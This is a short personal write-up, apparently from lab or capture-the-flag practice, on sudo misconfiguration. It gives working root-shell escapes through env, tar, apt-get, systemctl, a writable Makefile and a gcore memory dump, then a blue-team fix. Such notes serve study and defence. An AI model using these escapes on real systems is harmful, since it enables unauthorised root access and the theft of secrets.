# sudo Misconfiguration

My number-one root path — ~12 of 38 boxes. `sudo -l` lists what I can run as root; if that
binary can spawn a shell, read/write arbitrary files, or run a sub-command, it's over.

```bash
sudo -l                      # the check. do it first, every box.
```

## The recipes I actually used

Each of these was a real path; all are on [GTFOBins](https://gtfobins.github.io/) under
*Sudo*. The shape is always: *allowed binary → documented escape → root*.

```bash
sudo env /bin/sh                         # env: direct shell
sudo tar -cf /dev/null x --checkpoint=1 --checkpoint-action=exec=/bin/sh   # tar
sudo apt-get update -o APT::Update::Pre-Invoke::=/bin/sh                    # apt-get
sudo systemctl status trre               # systemctl: !sh to escape the less pager
# gcore <pid>  → dump a root process's memory to recover a plaintext secret
```

**Writable target run via sudo.** When sudo let me run a *specific script/manifest I could
edit* (`app.rb`, `composer.json`, a `Makefile`), I put the shell in the file it runs:

```bash
# e.g. sudo make install  where the Makefile is writable:
printf 'install:\n\t/bin/bash -p\n' > Makefile && sudo make install
```

**Restricted sudo, bypassed.** Where direct shells were blacklisted (`!/bin/bash`,
`!/bin/sh`) but I could `systemctl daemon-reload` + `restart` a **writable** unit, the unit
*was* the escape — see
[writable services & scripts](writable-services-scripts.md).

## Root cause & fix

Over-broad sudoers: a GTFOBins-listed binary, a user-writable target script, or a blanket
`(ALL) ALL`.

**Fix (blue team):** grant the narrowest possible command, never a shell-escapable binary
or a user-writable script; drop blanket grants; log sudo use and audit sudoers against
GTFOBins.

*— boaz*
